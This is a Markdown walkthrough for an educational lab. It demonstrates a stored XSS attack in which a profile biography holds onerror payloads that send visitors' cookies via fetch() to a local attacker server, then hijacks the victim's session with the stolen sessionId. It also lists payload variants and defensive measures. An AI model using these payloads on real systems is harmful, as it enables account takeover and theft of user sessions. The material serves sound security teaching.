# Profile XSS Attack - Complete Guide

## Scenario

You want to inject malicious code in your profile biography so that when OTHER users view your profile, their cookies get stolen.

---

## Step-by-Step Attack

### Phase 1: Setup the Malicious Profile (Attacker)

1. **Open browser** and go to `http://localhost:3000`

2. **Login as attacker:**
   - Username: `admin`
   - Password: `admin123`

3. **Go to "Profile" tab**

4. **Inject XSS payload in biography:**
   ```html
   <img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
   ```

5. **Click "Update Profile"**

6. **Verify the payload is there** - you should see the profile preview showing your malicious bio

7. **Open attacker panel** in a new tab: `http://localhost:4000/panel.html`
   - Keep this tab open to see stolen cookies arrive

---

### Phase 2: Victim Views the Profile

8. **Open a NEW browser window** (or incognito/private mode)

9. **Go to** `http://localhost:3000`

10. **Login as victim:**
    - Username: `usuario`
    - Password: `pass123`

11. **Go to "Users" tab** - you'll see a list of registered users:
    - admin
    - usuario

12. **Click on "admin"** (the user with malicious bio)

13. **BOOM!** The XSS executes and steals the victim's cookie

---

### Phase 3: Verify the Attack

14. **Go back to the attacker panel** (`http://localhost:4000/panel.html`)

15. **You should see a new stolen cookie** with:
    - Cookie value containing `sessionId=...`
    - Timestamp
    - User agent

16. **Copy the sessionId** from the stolen cookie

---

### Phase 4: Manual Session Hijacking

17. **Open a NEW incognito/private window**

18. **Go to** `http://localhost:3000`

19. **Open DevTools** (F12 or right-click → Inspect)

20. **Go to "Application" tab** (Chrome) or "Storage" tab (Firefox)

21. **Click on "Cookies" → `http://localhost:3000`**

22. **Add a new cookie manually:**
    - Click the "+" icon or right-click → Add cookie
    - **Name:** `sessionId`
    - **Value:** (paste the stolen sessionId from attacker panel)
    - **Domain:** `localhost`
    - **Path:** `/`
    - Save the cookie

23. **Reload the page** (F5 or Ctrl+R)

24. **SUCCESS!** You're now logged in as `usuario` without knowing their password

---

## Why This Works

1. **Stored XSS:** The malicious payload is stored in the database (in-memory in this lab)
2. **No Sanitization:** The biography field is not sanitized when displayed
3. **innerHTML:** The frontend uses `innerHTML` to render the bio, which executes event handlers
4. **No HttpOnly:** The cookie doesn't have the HttpOnly flag, so JavaScript can access it
5. **Users Tab:** The new "Users" feature allows viewing other users' profiles, triggering the XSS

---

## Visual Flow

```
ATTACKER                          VICTIM                         ATTACKER PANEL
--------                          ------                         --------------
1. Login as admin
2. Go to Profile
3. Inject XSS in bio
4. Save profile
                                  5. Login as usuario
                                  6. Go to Users tab
                                  7. Click on admin
                                  8. XSS executes! ──────────→  9. Cookie arrives!
10. Open incognito window
11. Open DevTools (F12)
12. Go to Cookies section
13. Add cookie manually:
    - Name: sessionId
    - Value: (stolen value)
14. Reload page
15. Now logged in as usuario! ✓
```

---

## Testing Checklist

- [ ] Attacker server is running on port 4000
- [ ] Vulnerable app is running on port 3000
- [ ] Admin user profile has XSS payload in bio
- [ ] Attacker panel is open to monitor cookies
- [ ] Victim user can see the "Users" tab
- [ ] Clicking on admin's profile triggers XSS
- [ ] Cookie appears in attacker panel
- [ ] SessionId can be used to hijack the session

---

## Variations

### Test Payload (Alert)
First, test with a simple alert to confirm XSS works:
```html
<img src=x onerror=alert('XSS in profile!')>
```

### Cookie + URL Theft
Steal both cookie and current page URL:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie+'&url='+window.location.href)">
```

### Silent Redirect
Redirect victim to malicious page after stealing cookie:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie);setTimeout(()=>window.location='http://localhost:4000/malicious.html',1000)">
```

---

## Real-World Impact

This type of attack is extremely dangerous because:

1. **Persistence:** The XSS persists in the database
2. **Multiple Victims:** Every user who views the profile becomes a victim
3. **Silent:** The victim doesn't notice anything suspicious
4. **Session Hijacking:** Attacker gains full account access
5. **No Password Needed:** Bypasses authentication completely

---

## Defense Measures (NOT implemented in this lab)

To prevent this attack, implement:

1. **Input Sanitization:** Strip HTML tags from user input
2. **Output Encoding:** Encode special characters when displaying
3. **HttpOnly Cookies:** Set `httpOnly: true` flag
4. **Content Security Policy (CSP):** Restrict script execution
5. **Same-Site Cookies:** Prevent cross-site cookie access

---

**Remember:** This lab is for educational purposes only. Never perform these attacks on real systems without explicit authorization.
